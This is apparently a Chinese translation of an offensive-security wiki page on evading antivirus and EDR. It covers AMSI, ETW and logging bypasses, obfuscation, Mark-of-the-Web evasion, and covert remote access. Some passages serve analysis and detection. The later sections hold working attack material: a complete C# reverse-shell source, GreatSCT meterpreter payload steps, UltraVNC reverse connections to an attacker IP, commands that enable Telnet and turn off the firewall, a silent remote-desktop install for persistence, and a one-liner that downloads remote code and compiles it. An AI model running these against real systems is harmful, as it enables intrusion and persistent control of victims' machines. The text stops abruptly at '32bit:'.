你可以使用诸如 **[https://github.com/cobbr/PSAmsi](https://github.com/cobbr/PSAmsi)** 和 **[https://github.com/RythmStick/AMSITrigger](https://github.com/RythmStick/AMSITrigger)** 这样的工具，从当前进程的内存中移除检测到的 AMSI 特征码。此工具会扫描当前进程的内存以查找 AMSI 特征码，然后用 NOP 指令覆盖它，从而将其从内存中有效移除。

**使用 AMSI 的 AV/EDR 产品**

你可以在 **[https://github.com/subat0mik/whoamsi](https://github.com/subat0mik/whoamsi)** 中找到使用 AMSI 的 AV/EDR 产品列表。

**使用 PowerShell 2 版本**
如果你使用 PowerShell 2 版本，AMSI 将不会加载，因此你可以运行脚本而不受 AMSI 扫描。你可以这样做：

```bash
powershell.exe -version 2
```

## <span class="translation-source-anchor" id="ps-logging"></span>PS 日志记录

PowerShell 日志记录是一项功能，可记录系统上执行的所有 PowerShell 命令。这对于审计和故障排查很有帮助，但也可能成为**希望逃避检测的攻击者面临的问题**。

要绕过 PowerShell 日志记录，可以使用以下技术：

- **禁用 PowerShell 转录和模块日志记录**：可以使用 [https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs](https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs) 等工具来实现。
- **使用 PowerShell 2 版本**：如果你使用 PowerShell 2 版本，AMSI 将不会加载，因此你可以运行脚本而不受 AMSI 扫描。你可以这样做：`powershell.exe -version 2`
- **使用非托管 PowerShell 会话**：使用 [UnmanagedPowerShell](https://github.com/leechristensen/UnmanagedPowerShell) 承载 PowerShell，而不启动 `powershell.exe`（Cobalt Strike 的 `powerpick` 所采用的方法）。这种方法可以规避专门针对 `powershell.exe` 进程的控制，但并不会自动禁用 AMSI、脚本块日志记录或其他所有 PowerShell 防护；防护覆盖范围取决于运行时和宿主实现。


## <span class="translation-source-anchor" id="obfuscation"></span>混淆

> [!TIP]
> 多种混淆技术依赖加密数据，这会增加二进制文件的熵，使 AV 和 EDR 更容易检测到它。对此要谨慎，或许只对代码中敏感或需要隐藏的特定部分进行加密。

### <span class="translation-source-anchor" id="deobfuscating-confuserex-protected-net-binaries"></span>反混淆受 ConfuserEx 保护的 .NET 二进制文件

分析使用 ConfuserEx 2（或其商业分支版本）的恶意软件时，通常会遇到多层保护，这些保护会阻止反编译器和沙箱运行。以下工作流程可以可靠地**还原出接近原始状态的 IL**，之后可使用 dnSpy 或 ILSpy 等工具将其反编译为 C#。<sup>[[10]](#references)</sup>

1.  移除防篡改保护——ConfuserEx 会加密每个*方法体*，并在*模块*静态构造函数（`<Module>.cctor`）中解密。它还会修改 PE 校验和，因此任何修改都会导致二进制文件崩溃。使用 **AntiTamperKiller** 定位加密的元数据表、恢复 XOR 密钥，并重写干净的程序集：
   ```bash
   # https://github.com/wwh1004/AntiTamperKiller
   python AntiTamperKiller.py Confused.exe Confused.clean.exe
   ```
   输出包含 6 个防篡改参数（`key0-key3`、`nameHash`、`internKey`），这些参数在构建自己的解包器时可能会派上用场。

2.  符号/控制流恢复——将*干净*文件交给 **de4dot-cex**（一个支持 ConfuserEx 的 de4dot 分支版本）。
   ```bash
   de4dot-cex -p crx Confused.clean.exe -o Confused.de4dot.exe
   ```
   标志：
     • `-p crx` – 选择 ConfuserEx 2 配置文件
     • de4dot 将撤销控制流扁平化，恢复原始命名空间、类名和变量名，并解密常量字符串。

3.  移除代理调用——ConfuserEx 会将直接方法调用替换为轻量级包装器（也称为*代理调用*），以进一步妨碍反编译。使用 **ProxyCall-Remover** 将其移除：
   ```bash
   ProxyCall-Remover.exe Confused.de4dot.exe Confused.fixed.exe
   ```
   完成此步骤后，你应该会看到正常的 .NET API，例如 `Convert.FromBase64String` 或 `AES.Create()`，而不是晦涩的包装函数（`Class8.smethod_10`，……）。

4.  手动清理——在 dnSpy 中运行生成的二进制文件，搜索较大的 Base64 数据块，或搜索 `RijndaelManaged`/`TripleDESCryptoServiceProvider` 的使用情况，以定位*真正的*载荷。恶意软件通常会将其存储为在 `<Module>.byte_0` 中初始化的 TLV 编码字节数组。

上述链条可在**无需**运行恶意样本的情况下还原执行流程——这在离线工作站上工作时很有用。

> 🛈  ConfuserEx 会生成名为 `ConfusedByAttribute` 的自定义特性，可将其用作 IOC 来自动分流样本。

#### <span class="translation-source-anchor" id="one-liner"></span>一行命令
```bash
autotok.sh Confused.exe  # wrapper that performs the 3 steps above sequentially
```

---

- [**InvisibilityCloak**](https://github.com/h4wkst3r/InvisibilityCloak)**：C# 混淆器**
- [**Obfuscator-LLVM**](https://github.com/obfuscator-llvm/obfuscator)：本项目旨在提供一个开源的[LLVM](http://www.llvm.org/)编译套件分支，通过[代码混淆](<http://en.wikipedia.org/wiki/Obfuscation_(software)>)和防篡改来增强软件安全性。
- [**ADVobfuscator**](https://github.com/andrivet/ADVobfuscator)：ADVobfuscator 展示了如何利用 `C++11/14` 语言在编译时生成混淆代码，无需使用任何外部工具，也无需修改编译器。
- [**obfy**](https://github.com/fritzone/obfy)：通过 C++ 模板元编程框架生成混淆操作，为应用程序增加一层保护，让试图破解应用的人更加难以得手。
- [**Alcatraz**](https://github.com/weak1337/Alcatraz)：Alcatraz 是一款 x64 二进制混淆工具，能够混淆多种不同的 PE 文件，包括：.exe、.dll、.sys
- [**metame**](https://github.com/a0rtega/metame)：Metame 是一款适用于任意可执行文件的简单变形代码引擎。
- [**ropfuscator**](https://github.com/ropfuscator/ropfuscator)：ROPfuscator 是一款面向 LLVM 支持语言的细粒度代码混淆框架，使用 ROP（面向返回的编程）。ROPfuscator 在汇编代码层面混淆程序，将常规指令转换为 ROP 链，从而打破我们对正常控制流的固有认知。
- [**Nimcrypt**](https://github.com/icyguider/nimcrypt)：Nimcrypt 是一款使用 Nim 编写的 .NET PE 加密器
- [**inceptor**](https://github.com/klezVirus/inceptor)：Inceptor 能够将现有的 EXE/DLL 转换为 shellcode，然后加载它们

### <span class="translation-source-anchor" id="llvm-compiler-assisted-per-function-self-masking"></span>LLVM 编译器辅助的逐函数自掩蔽

改进后的 LLVM X86 后端可以在选定函数处于非活动状态时持续对其进行 XOR 掩蔽，而不是只在植入程序休眠期间掩蔽整个植入程序。Function Peekaboo 概念验证会选择反修饰名称中包含 `REG_` 的函数，在最终机器码周围注入与位置无关的入口/出口桩代码，并在 `.text` 中生成一个共享的掩蔽处理程序；源代码级别的签名和 Windows x64 调用约定保持不变。<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="backend-control-flow-transformation"></span>后端控制流转换

此转换应在指令选择和优化之后进行，因为它必须覆盖**每一条生成的返回指令**，并且需要知道精确的 x86 布局。一个发射前的 `MachineFunctionPass` 会找到最后一条 `MachineInstr::isReturn()`，将其删除，使最终路径落入追加的尾声代码，并将之前的返回指令替换为 `JMP_1 handler`。保留每条返回指令之前由编译器生成的栈/帧清理代码；只重定向返回指令本身。<sup>[[38]](#references)[[39]](#references)</sup>

`X86AsmPrinter::emitFunctionBodyStart()` 和 `emitFunctionBodyEnd()` 会发出每个函数的桩代码，而 `emitEndOfAsmFile()` 会发出处理程序。在不同发出阶段之间共享符号，可让序言分支跳转到稍后出现的尾声；对于手动发出的近跳转 `je`，应写入 `0F 84`，后跟四字节 MC 表达式 `target - address_after_je`。对处理程序的调用和跳转也可以发出为 `MCInst` 对象（`CALL64pcrel32` 和 `JMP_1`）。如果未选中的函数没有任何改动，通道必须返回 `false`；PoC 在这种情况下错误地返回了 `true`。<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="metadata-and-pre-crt-initialization"></span>元数据与 CRT 前初始化

PoC 将一个 XOR 密钥和 16 字节记录放在 `.funcmeta` 中；每条记录包含一个由加载器重定位的函数指针和一个运行时长度。虽然 C 字段的类型是 `uint32_t`，处理程序却会访问记录偏移 `+8` 处的 QWORD，从而同时读取长度及其填充，并按 `0x10` 的步长推进记录。PE 节名称最多只有八个字节，因此运行时查找会看到 `.funcmet`。外部修补程序会添加可执行的 `.stub`，将原入口点 RVA 保存在该桩代码中，并重定向 `AddressOfEntryPoint`；PIC 桩代码通过 `gs:[0x60]` → `[PEB+0x10]` 获取映像基址， 遍历 PE32+ 导入表以解析已导入的 `VirtualProtect`，并在 CRT 运行前执行。<sup>[[38]](#references)[[39]](#references)</sup>

初始化会在 `gs:[0xE8]` 中设置一个哨兵值，并调用所有元数据函数。其始终可读的序言会将函数起始地址记录在 `gs:[0xF0]` 中，检测哨兵值，并跳过仍未加密的函数体。随后，尾声使用 `call handler`；处理程序保存 13 个寄存器（`0x68` 字节）后，位于 `[rsp+0x68]` 的返回地址就是经过转换的函数末尾，因此可以将 `end - start` 写入其元数据记录。所有函数体都已加密后，桩代码会清除哨兵值，并跳转到 `ImageBase + original_entry_point_RVA`。<sup>[[38]](#references)[[39]](#references)</sup>

正常调用期间，序言会调用同一个对称处理程序来解密函数体。最终路径会落入追加的尾声，而每个更早的返回点都会直接跳转到共享处理程序。正常尾声也使用 `jmp handler`，而非 `call`，因此重新加密后，处理程序的 `ret` 会取用原调用者的返回地址，并保留函数结果 `RAX`。<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="masking-primitive-and-analysis-indicators"></span>加密原语与分析指标

处理程序会查找当前记录，跳过固定的可见序言（此构建中为 `0x46` 字节），将其余部分的保护属性改为 `PAGE_EXECUTE_READWRITE`，逐字节与密钥的低字节执行 XOR，然后将保护属性设为 `PAGE_EXECUTE_READ`。因此，同一循环会在进入时解密，并在每次正常退出时加密。<sup>[[38]](#references)[[39]](#references)</sup>

这种设计的高信号指标包括：<sup>[[38]](#references)[[39]](#references)</sup>

- 入口点位于可执行的 `.stub` 内，且 `.funcmet` 节中保存着密钥以及经过重定位的 `.text` 指针；
- CRT 前对 PEB、导入表和节表进行解析，随后通过每个元数据指针进行调用；
- 相同的 `call`/`pop` PIC 序言，以及被重定向到同一处理程序的大量返回点；
- 写入 `gs:[0xE8]`、`gs:[0xF0]` 和 `gs:[0xF8]`，随后反复执行 `VirtualProtect` 权限转换，并逐字节对映像映射的可执行页面进行 XOR 写入。

这是为了躲避内存扫描器，而非提供密码学保护：修补后的文件仍包含原始明文函数体，并且调试器可以在 `VirtualProtect` 或 XOR 循环处设置断点，转储当前活动函数。单字节 XOR、可读元数据以及固定的 `0x46` 边界，也让离线恢复变得轻而易举。<sup>[[38]](#references)[[39]](#references)</sup>

> [!WARNING]
> PoC 中的 TEB 槽位是线程局部的，但修改后的代码页是进程范围的。因此，并发或递归调用可能在另一个调用正在执行时再次切换指令；异常和非局部退出也可能绕过重新加密。健壮的实现必须同步这些转换，恢复通过 `lpflOldProtect` 返回的实际保护属性，避免硬编码存根长度，检查 x64 上 `call` 和 `jmp` 路径的栈对齐，并在重写可执行字节后调用 `FlushInstructionCache`。Microsoft 明确指出，修改可执行代码时，指令缓存一致性由调用方负责。<sup>[[38]](#references)[[39]](#references)[[40]](#references)</sup>

## <span class="translation-source-anchor" id="smartscreen--motw"></span>SmartScreen 与 MoTW

你可能在从互联网下载某些可执行文件并运行时见过这个屏幕。

Microsoft Defender SmartScreen 是一种安全机制，旨在保护最终用户，避免其运行可能带有恶意的应用程序。

<figure><img src="../images/image (664).png" alt=""><figcaption></figcaption></figure>

SmartScreen 主要基于信誉机制运行，这意味着下载次数不多的应用程序会触发 SmartScreen，从而向最终用户发出警告并阻止其运行文件（不过，点击“更多信息”->“仍要运行”仍可运行该文件）。

**MoTW**（Web 标记）是一种 [NTFS 备用数据流](<https://en.wikipedia.org/wiki/NTFS#Alternate_data_stream_(ADS)>)，其名称为 Zone.Identifier；从互联网下载文件时，系统会自动创建该数据流，并记录文件的下载来源 URL。

<figure><img src="../images/image (237).png" alt=""><figcaption><p>检查从互联网下载的文件的 Zone.Identifier ADS。</p></figcaption></figure>

> [!TIP]
> 需要注意的是，使用**可信**签名证书签名的可执行文件**不会触发 SmartScreen**。

防止载荷被添加 Web 标记的一种非常有效的方法，是将其打包到 ISO 等容器中。这是因为 Mark-of-the-Web (MOTW)**无法**应用于**非 NTFS**卷。

<figure><img src="../images/image (640).png" alt=""><figcaption></figcaption></figure>

[**PackMyPayload**](https://github.com/mgeeky/PackMyPayload/) 是一款将载荷打包到输出容器中的工具，可用于规避 Web 标记。

用法示例：

```bash
PS C:\Tools\PackMyPayload> python .\PackMyPayload.py .\TotallyLegitApp.exe container.iso

+      o     +              o   +      o     +              o
    +             o     +           +             o     +         +
    o  +           +        +           o  +           +          o
-_-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-_-_-_-_-_-_-_,------,      o
   :: PACK MY PAYLOAD (1.1.0)       -_-_-_-_-_-_-|   /\_/\
   for all your container cravings   -_-_-_-_-_-~|__( ^ .^)  +    +
-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-__-_-_-_-_-_-_-''  ''
+      o         o   +       o       +      o         o   +       o
+      o            +      o    ~   Mariusz Banach / mgeeky    o
o      ~     +           ~          <mb [at] binary-offensive.com>
    o           +                         o           +           +

[.] Packaging input file to output .iso (iso)...
Burning file onto ISO:
    Adding file: /TotallyLegitApp.exe

[+] Generated file written to (size: 3420160): container.iso
```

下面演示如何使用 [PackMyPayload](https://github.com/mgeeky/PackMyPayload/) 将载荷打包到 ISO 文件中，以绕过 SmartScreen。

<figure><img src="../images/packmypayload_demo.gif" alt=""><figcaption></figcaption></figure>

## ETW

Windows 事件跟踪（ETW）是 Windows 中一种强大的日志记录机制，允许应用程序和系统组件**记录事件**。不过，安全产品也可以利用它来监视和检测恶意活动。

与禁用（绕过）AMSI 类似，也可以让用户空间进程中的 **`EtwEventWrite`** 函数立即返回，而不记录任何事件。具体做法是在内存中修补该函数，使其立即返回，从而有效禁用该进程的 ETW 日志记录。

更多信息见 **[https://blog.xpnsec.com/hiding-your-dotnet-etw/](https://blog.xpnsec.com/hiding-your-dotnet-etw/) 和 [https://github.com/repnz/etw-providers-docs/](https://github.com/repnz/etw-providers-docs/)**。<sup>[[33]](#references)[[34]](#references)</sup>


## <span class="translation-source-anchor" id="c-assembly-reflection"></span>C# 程序集反射

在内存中加载 C# 二进制文件早已不是什么新鲜事；时至今日，这仍是运行后渗透工具、躲避杀毒软件检测的绝佳方式。

由于有效负载会直接加载到内存中，而不会接触磁盘，因此我们只需考虑为整个进程修补 AMSI。

大多数 C2 框架（sliver、Covenant、metasploit、CobaltStrike、Havoc 等）都已支持直接在内存中执行 C# 程序集，但实现方式各不相同：

- **派生\&运行**

这种方式会**生成一个一次性牺牲进程**，将后渗透恶意代码注入该进程，执行代码，并在完成后终止该进程。这种方式既有优点，也有缺点。派生并运行的好处是，执行发生在 Beacon 植入体进程**之外**。这意味着，如果我们的后渗透行动出了问题或被发现，我们的**植入体存活**的**概率会大得多**。缺点是，你被**行为检测**发现的**概率更高**。

<figure><img src="../images/image (215).png" alt=""><figcaption></figcaption></figure>

- **内联**

这种方式是将后渗透恶意代码注入**其自身进程**。这样，你就可以避免创建新进程并让它接受 AV 扫描；但缺点是，如果有效负载执行出错，进程可能会崩溃，因此**丢失信标**的**可能性会大得多**。

<figure><img src="../images/image (1136).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> 如需进一步了解 C# 程序集加载，请参阅这篇文章 [https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/](https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/) 以及他们的 InlineExecute-Assembly BOF（[https://github.com/xforcered/InlineExecute-Assembly](https://github.com/xforcered/InlineExecute-Assembly)）

你也可以**通过 PowerShell**加载 C# 程序集，参见 [Invoke-SharpLoader](https://github.com/S3cur3Th1sSh1t/Invoke-SharpLoader) 和 [S3cur3th1sSh1t 的视频](https://www.youtube.com/watch?v=oe11Q-3Akuk)。

## <span class="translation-source-anchor" id="nativeaot-webassembly-repackaging-of-net-tools-wasmforge"></span>.NET 工具的 NativeAOT WebAssembly 重新打包（WasmForge）

常规 `execute-assembly` 技术会保留可识别的 MSIL，并最终初始化 CLR。**WasmForge** 则改用不同的执行环境：将 C# 项目迁移到实验性的 NativeAOT-LLVM WASI 目标， 提前将其编译为 WebAssembly，并将该模块嵌入基于 Wazero 的 Windows PE 宿主中。生成的进程不需要目标系统上的 CLR、JIT 或 `dotnet` 宿主，因此仅依据托管程序集名称、CLR 加载、AMSI 或 .NET ETW 的规则将无法直接观察到它。这是一种规避检测/打包技术，而非绕过权限边界——来宾程序保留原工具的权限及可观察到的操作系统行为。<sup>[[44]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="building-a-c-project"></span>构建 C# 项目

推荐使用项目的 Docker 环境进行构建，因为其中包含 .NET 10 SDK、NativeAOT-LLVM 工作负载、WASI SDK 24.0、链接器和签名依赖项。系统会自动检测 `.csproj`；一键构建将完成迁移、兼容性修补、WASM 编译、PE 伪造和签名。<sup>[[45]](#references)</sup>

```bash
# From the WasmForge repository
make docker-build
make docker-run DOCKER_SRC=/path/to/Seatbelt DOCKER_PROJECT=seatbelt

# Equivalent direct build when all prerequisites are installed
GOOS=windows GOARCH=amd64 ./wasmforge build --win32-apis \
  -o seatbelt.exe /path/to/Seatbelt/Seatbelt/
```

若要排查问题或检查生成的代码，可将流程拆分为 `wasmforge dotnet-migrate <dir>`、`wasmforge dotnet-patch <dir>`、`dotnet publish -c Release -r wasi-wasm`，以及最后的 `wasmforge build --wasm <module> --nativeaot --win32-apis -o <output.exe>`。构建映像还使用 `wasm-component-ld` 包装器，以避开 WASI Preview 2 组件编码，并生成嵌入式运行时所需的普通模块。<sup>[[44]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="bridging-wasm32-c-to-x64-win32"></span>将 wasm32 C# 桥接到 x64 Win32

这并非透明的重新编译。NativeAOT-WASI 缺少或更改了面向 Windows 的 BCL 功能，而 wasm32 来宾通常分配四字节的指针槽，x64 API 却可能返回八字节指针。WasmForge 通过以下生成层解决这两个问题：<sup>[[44]](#references)</sup>

1. 源代码修补器会修正 AOT 特有的语义差异，并将不受支持的注册表、管道、WMI、身份验证、目录服务、文件版本、LSA 等调用重定向到 `Wf*` 辅助函数。
2. P/Invoke 扫描器会生成 NativeAOT `DirectPInvoke` 映射，使 `[DllImport]` 调用绑定到已链接的 C 桥接符号，而不是在来宾环境中动态加载所声明的 DLL。
3. 指向主机的指针在 C# 中使用 `ulong`，在 C 中使用 `uint64_t`。通用分发器会将调用转发给主机的 Win32 处理程序；`out8_mask` 用于标记确实为八字节的输出槽，其高位必须保留。对于未标记的 wasm32 格式输出，会采用快照/还原保护，避免 x64 写入破坏相邻的四个字节。
4. 专用主机桥接程序负责处理不适用于通用系统调用分发的操作，例如 LSA 票据缓存访问、返回结构化结果的 Kerberos/BCrypt 操作、TCP KDC 通信以及 LDAP 查询。

例如，`version.dll!VerQueryValueW` 的包装器会传递四个主机地址，并设置位 2 和位 3（`0xC`），因为值指针和长度都是八字节输出槽。包装器本身保持通用，将 DLL 名称、导出名称、参数和掩码交给 `wf_call_v2`；主机负责转换指针并调用原生 API。<sup>[[44]](#references)</sup>

```c
uint32_t version_VerQueryValueW_v2(uint64_t block, uint64_t subblock,
    uint64_t value_out, uint64_t length_out) {
    return (uint32_t)wf_call_v2("version.dll", "VerQueryValueW", 4,
        0xC, block, subblock, value_out, length_out);
}
```

### <span class="translation-source-anchor" id="limitations-and-detection-pivots"></span>局限性与检测切入点

大量使用反射的代码、动态程序集加载、任意原生回调，以及返回到 WASM 内存中的复杂 x64 结构，仍可能需要针对每种工具进行修补，或者直接无法运行。通用 WASI Preview 2 套接字也可能落到空操作存根，因此受支持的工具会使用特定于协议的主机垫片。请针对原生版本逐条验证每个命令，不要假设功能完全一致。<sup>[[44]](#references)[[45]](#references)</sup>

这种技术改变的是遥测特征，而非让载荷隐形。检测可转而关注包含或生成 WASM 模块的 PE、类似 Wazero 的运行时行为、异常的主机/来宾内存分配与复制、通用直接 Win32 分发、签名和 PE 资源异常，以及由此产生的 API 调用和网络流量。因此，缺少 CLR 加载、AMSI 或 .NET ETW 事件，不应被视为进程无害的证据。<sup>[[44]](#references)</sup>

## <span class="translation-source-anchor" id="using-other-programming-languages"></span>使用其他编程语言

如 [**https://github.com/deeexcee-io/LOI-Bins**](https://github.com/deeexcee-io/LOI-Bins) 中所述，可以通过让受感染的计算机访问**安装在攻击者控制的 SMB 共享上的解释器环境**，使用其他语言执行恶意代码。

允许访问 SMB 共享上的解释器二进制文件和环境后，便可在受感染计算机的内存中**执行这些语言编写的任意代码**。

该仓库指出：Defender 仍会扫描脚本，但借助 Go、Java、PHP 等语言，我们可以**更灵活地绕过静态特征检测**。使用这些语言编写的随机、未混淆反向 Shell 脚本进行测试，结果证明可行。

## <span class="translation-source-anchor" id="webassembly-re-hosting-for-static-analysis-evasion"></span>通过 WebAssembly 重新托管来规避静态分析

<a id="bridging-linear-memory-to-native-apis"></a>
<a id="per-build-wasm-vm-polymorphism"></a>
<a id="camouflaging-the-outer-go-executable"></a>

{{#ref}}
virtualized-payload-execution.md#webassembly-re-hosting-for-static-analysis-evasion
{{#endref}}

## <span class="translation-source-anchor" id="tokenstomping"></span>令牌践踏

令牌践踏会操纵 EDR 或 AV 等安全产品的访问令牌。降低令牌权限可以让进程继续运行，同时阻止其执行特权检查或修复操作。

为防止这种情况，Windows 可以**阻止外部进程**获取安全进程令牌的句柄。

- [**https://github.com/pwn1sher/KillDefender/**](https://github.com/pwn1sher/KillDefender/)
- [**https://github.com/MartinIngesen/TokenStomp**](https://github.com/MartinIngesen/TokenStomp)
- [**https://github.com/nick-frischkorn/TokenStripBOF**](https://github.com/nick-frischkorn/TokenStripBOF)

## <span class="translation-source-anchor" id="using-trusted-software"></span>使用可信软件

### <span class="translation-source-anchor" id="chrome-remote-desktop"></span>Chrome 远程桌面

如[**这篇博客文章**](https://trustedsec.com/blog/abusing-chrome-remote-desktop-on-red-team-operations-a-practical-guide)所述，只需在受害者的电脑上部署 Chrome 远程桌面，然后利用它接管电脑并维持持久访问即可：<sup>[[35]](#references)</sup>
1. 从 https://remotedesktop.google.com/, 下载，点击“通过 SSH 设置”，然后点击 Windows 的 MSI 文件以下载 MSI 文件。
2. 在受害者的电脑上静默运行安装程序（需要管理员权限）：`msiexec /i chromeremotedesktophost.msi /qn`
3. 返回 Chrome 远程桌面页面并点击“下一步”。随后向导会要求你进行授权；点击“授权”按钮继续。
4. 执行提供的命令并进行必要的调整：`"%PROGRAMFILES(X86)%\Google\Chrome Remote Desktop\CurrentVersion\remoting_start_host.exe" --code="YOUR_UNIQUE_CODE" --redirect-url="https://remotedesktop.google.com/_/oauthredirect" --name=%COMPUTERNAME% --pin=111111` （`--pin` 参数无需使用图形界面即可设置 PIN。）
 

## <span class="translation-source-anchor" id="advanced-evasion"></span>高级规避

{{#ref}}
virtualized-payload-execution.md
{{#endref}}

规避是一个非常复杂的话题，有时你必须考虑单个系统中许多不同的遥测来源，因此在成熟的环境中几乎不可能完全不被发现。

你所面对的每个环境都有各自的优势和弱点。

我强烈建议你观看 [@ATTL4S](https://twitter.com/DaniLJ94) 的这场演讲，以初步了解更多高级规避技术。


{{#ref}}
https://vimeo.com/502507556?embedded=true&owner=32913914&source=vimeo_logo
{{#endref}}

这也是 [@mariuszbit](https://twitter.com/mariuszbit) 关于纵深规避的另一场精彩演讲。


{{#ref}}
https://www.youtube.com/watch?v=IbA7Ung39o4
{{#endref}}

## <span class="translation-source-anchor" id="old-techniques"></span>**旧技术**

### <span class="translation-source-anchor" id="check-which-parts-defender-finds-as-malicious"></span>**检查 Defender 判定为恶意的部分**

你可以使用 [**ThreatCheck**](https://github.com/rasta-mouse/ThreatCheck)，它会不断**移除二进制文件的部分内容**，直到**找出 Defender 判定为恶意的部分**，并将其拆分出来提供给你。\
另一个实现**相同功能的工具是** [**avred**](https://github.com/dobin/avred)，它提供开放的网页服务，网址为[**https://avred.r00ted.ch/**](https://avred.r00ted.ch/)

### <span class="translation-source-anchor" id="telnet-server"></span>**Telnet 服务器**

在 Windows 10 之前，所有 Windows 系统都附带可安装的 **Telnet 服务器**（需要管理员权限），安装命令如下：

```bash
pkgmgr /iu:"TelnetServer" /quiet
```

设置为系统启动时**启动**，并立即**运行**：

```bash
sc config TlntSVR start= auto obj= localsystem
```

**更改 Telnet 端口**（以隐藏痕迹）并禁用防火墙：

```
tlntadmn config port=80
netsh advfirewall set allprofiles state off
```

### UltraVNC

从这里下载：[http://www.uvnc.com/downloads/ultravnc.html](http://www.uvnc.com/downloads/ultravnc.html)（需要的是 bin 下载包，而不是安装程序）

**在主机上**：运行 _**winvnc.exe**_ 并配置服务器：

- 启用“_禁用托盘图标_”选项
- 在“_VNC 密码_”中设置密码
- 在 _仅查看密码_ 中设置密码

然后，将二进制文件 _**winvnc.exe**_ 和**新创建的**文件 _**UltraVNC.ini**_ 放入**受害者**的设备中

#### <span class="translation-source-anchor" id="reverse-connection"></span>**反向连接**

**攻击者**应在其**主机**上**执行**二进制文件`vncviewer.exe -listen 5900`，以便它处于 **准备就绪**，等待接收反向**VNC 连接**。然后，在**受害者**的设备上：启动 winvnc 守护进程 `winvnc.exe -run` 并运行 `winwnc.exe [-autoreconnect] -connect <attacker_ip>::5900`

**警告：** 为保持隐蔽，有几件事不能做

- 如果 `winvnc` 已在运行，请勿启动它，否则会触发[弹出窗口](https://i.imgur.com/1SROTTl.png)。使用 `tasklist | findstr winvnc` 检查它是否正在运行
- 启动 `winvnc` 时，如果同一目录中没有 `UltraVNC.ini`，请勿启动，否则会导致[配置窗口](https://i.imgur.com/rfMQWcf.png)打开
- 请勿运行 `winvnc -h` 查看帮助，否则会触发[弹出窗口](https://i.imgur.com/oc18wcu.png)

### GreatSCT

从此处下载：[https://github.com/GreatSCT/GreatSCT](https://github.com/GreatSCT/GreatSCT)

```
git clone https://github.com/GreatSCT/GreatSCT.git
cd GreatSCT/setup/
./setup.sh
cd ..
./GreatSCT.py
```

在 GreatSCT 中：

```
use 1
list #Listing available payloads
use 9 #rev_tcp.py
set lhost 10.10.14.0
sel lport 4444
generate #payload is the default name
#This will generate a meterpreter xml and a rcc file for msfconsole
```

现在使用 `msfconsole -r file.rc` **启动监听器**，并使用以下命令**执行** **XML 载荷**：

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\msbuild.exe payload.xml
```

**当前的 Defender 会很快终止该进程。**

有关从预编译的 .NET DLL 加载而非内联编译的 MSBuild 任务，请参阅 [MSBuild 预编译 .NET 任务](../generic-hacking/reverse-shells/windows.md#precompiled-net-tasks)。

### <span class="translation-source-anchor" id="compiling-our-own-reverse-shell"></span>编译我们自己的反向 Shell

https://medium.com/@Bank_Security/undetectable-c-c-reverse-shells-fab4c0ec4f15

#### <span class="translation-source-anchor" id="first-c-revershell"></span>第一个 C# 反向 Shell

使用以下命令编译：

```
c:\windows\Microsoft.NET\Framework\v4.0.30319\csc.exe /t:exe /out:back2.exe C:\Users\Public\Documents\Back1.cs.txt
```

使用方法：

```
back.exe <ATTACKER_IP> <PORT>
```

```csharp
// From https://gist.githubusercontent.com/BankSecurity/55faad0d0c4259c623147db79b2a83cc/raw/1b6c32ef6322122a98a1912a794b48788edf6bad/Simple_Rev_Shell.cs
using System;
using System.Text;
using System.IO;
using System.Diagnostics;
using System.ComponentModel;
using System.Linq;
using System.Net;
using System.Net.Sockets;


namespace ConnectBack
{
	public class Program
	{
		static StreamWriter streamWriter;

		public static void Main(string[] args)
		{
			using(TcpClient client = new TcpClient(args[0], System.Convert.ToInt32(args[1])))
			{
				using(Stream stream = client.GetStream())
				{
					using(StreamReader rdr = new StreamReader(stream))
					{
						streamWriter = new StreamWriter(stream);

						StringBuilder strInput = new StringBuilder();

						Process p = new Process();
						p.StartInfo.FileName = "cmd.exe";
						p.StartInfo.CreateNoWindow = true;
						p.StartInfo.UseShellExecute = false;
						p.StartInfo.RedirectStandardOutput = true;
						p.StartInfo.RedirectStandardInput = true;
						p.StartInfo.RedirectStandardError = true;
						p.OutputDataReceived += new DataReceivedEventHandler(CmdOutputDataHandler);
						p.Start();
						p.BeginOutputReadLine();

						while(true)
						{
							strInput.Append(rdr.ReadLine());
							//strInput.Append("\n");
							p.StandardInput.WriteLine(strInput);
							strInput.Remove(0, strInput.Length);
						}
					}
				}
			}
		}

		private static void CmdOutputDataHandler(object sendingProcess, DataReceivedEventArgs outLine)
        {
            StringBuilder strOutput = new StringBuilder();

            if (!String.IsNullOrEmpty(outLine.Data))
            {
                try
                {
                    strOutput.Append(outLine.Data);
                    streamWriter.WriteLine(strOutput);
                    streamWriter.Flush();
                }
                catch (Exception err) { }
            }
        }

	}
}
```

### <span class="translation-source-anchor" id="c-using-compiler"></span>C# 编译器用法

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt.txt REV.shell.txt
```

[REV.txt：https://gist.github.com/BankSecurity/812060a13e57c815abe21ef04857b066](https://gist.github.com/BankSecurity/812060a13e57c815abe21ef04857b066)

[REV.shell：https://gist.github.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639](https://gist.github.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639)

自动下载并执行：

```csharp
64bit:
powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/812060a13e57c815abe21ef04857b066/raw/81cd8d4b15925735ea32dff1ce5967ec42618edc/REV.txt', '.\REV.txt') }" && powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639/raw/4137019e70ab93c1f993ce16ecc7d7d07aa2463f/Rev.Shell', '.\Rev.Shell') }" && C:\Windows\Microsoft.Net\Framework64\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt Rev.Shell

32bit:
